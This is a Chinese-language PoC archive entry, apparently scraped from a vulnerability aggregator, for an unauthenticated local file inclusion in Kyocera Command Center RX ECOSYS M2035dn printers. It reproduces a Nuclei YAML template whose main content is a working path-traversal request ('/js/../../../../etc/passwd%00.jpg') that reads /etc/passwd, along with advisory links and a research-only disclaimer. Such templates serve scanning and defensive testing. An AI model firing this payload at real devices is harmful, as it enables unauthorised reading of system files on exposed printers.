---
title: 'kyocera-m2035dn-lfi: Kyocera Command Center RX ECOSYS M2035dn - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: kyocera-m2035dn-lfi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kyocera-m2035dn-lfi.yaml
biupoc_url: https://poc.biu.life/ti/l4peczYoHMpmpLRQAq3vzz7tgg2V6dgpVckxvXrSkeI8QLufIip_qemNbDsWFQcNkHzmVmuWY9SOfK_3sqhFDktdSNxHgwez3WAPNAlUXX0RiDktc-3dkj8vYXSUBnWLBagMqA
references:
- https://s4e.io/tools/kyocera-command-center-rx-ecosys-m2035dn-local-file-inclusion
- https://www.exploit-db.com/exploits/50738
- https://nvd.nist.gov/vuln/detail/CVE-2022-50932
- https://www.vulncheck.com/advisories/kyocera-command-center-rx-ecosys-mdn-directory-traversal-file-disclosure-unauthenticated
- https://github.com/advisories/GHSA-c2fp-7r5m-8697
- https://www.sentinelone.com/vulnerability-database/cve-2022-50932/
- https://www.kyoceradocumentsolutions.com/in/en/support-and-download/service-center/20230721.html
- https://cve.imfht.com/product/Kyocera%20Command%20Center%20RX?lang=en
---

# kyocera-m2035dn-lfi: Kyocera Command Center RX ECOSYS M2035dn - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/l4peczYoHMpmpLRQAq3vzz7tgg2V6dgpVckxvXrSkeI8QLufIip_qemNbDsWFQcNkHzmVmuWY9SOfK_3sqhFDktdSNxHgwez3WAPNAlUXX0RiDktc-3dkj8vYXSUBnWLBagMqA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：kyocera-m2035dn-lfi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kyocera Command Center RX ECOSYS M2035dn is vulnerable to unauthenticated local file inclusion.

## PoC

```yaml
id: kyocera-m2035dn-lfi

info:
  name: Kyocera Command Center RX ECOSYS M2035dn - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: Kyocera Command Center RX ECOSYS M2035dn is vulnerable to unauthenticated local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/50738
    - https://www.kyoceradocumentsolutions.com/asia/en/products/business-application/command-center-rx.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: edb,printer,iot,kyocera,lfi,intrusive,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/js/../../../../../../../../etc/passwd%00.jpg"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009a5576cdb0b55178bf9d77aa7147e5d4065e48b7a9499ae3e085c71bf56f0e910221008126bd9f64e60fb763b67c3fa2ca14e39b0bfb41c505da8f08d91b4111a6bc8d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kyocera-m2035dn-lfi-kyocera-command-center-rx-ecosys-m2035dn-local-file-inclusion.yaml`](../../pocs/2025/2025_kyocera-m2035dn-lfi-kyocera-command-center-rx-ecosys-m2035dn-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kyocera-m2035dn-lfi.yaml
- https://s4e.io/tools/kyocera-command-center-rx-ecosys-m2035dn-local-file-inclusion
- https://www.exploit-db.com/exploits/50738
- https://nvd.nist.gov/vuln/detail/CVE-2022-50932
- https://www.vulncheck.com/advisories/kyocera-command-center-rx-ecosys-mdn-directory-traversal-file-disclosure-unauthenticated
- https://github.com/advisories/GHSA-c2fp-7r5m-8697
- https://www.sentinelone.com/vulnerability-database/cve-2022-50932/
- https://www.kyoceradocumentsolutions.com/in/en/support-and-download/service-center/20230721.html
- https://cve.imfht.com/product/Kyocera%20Command%20Center%20RX?lang=en
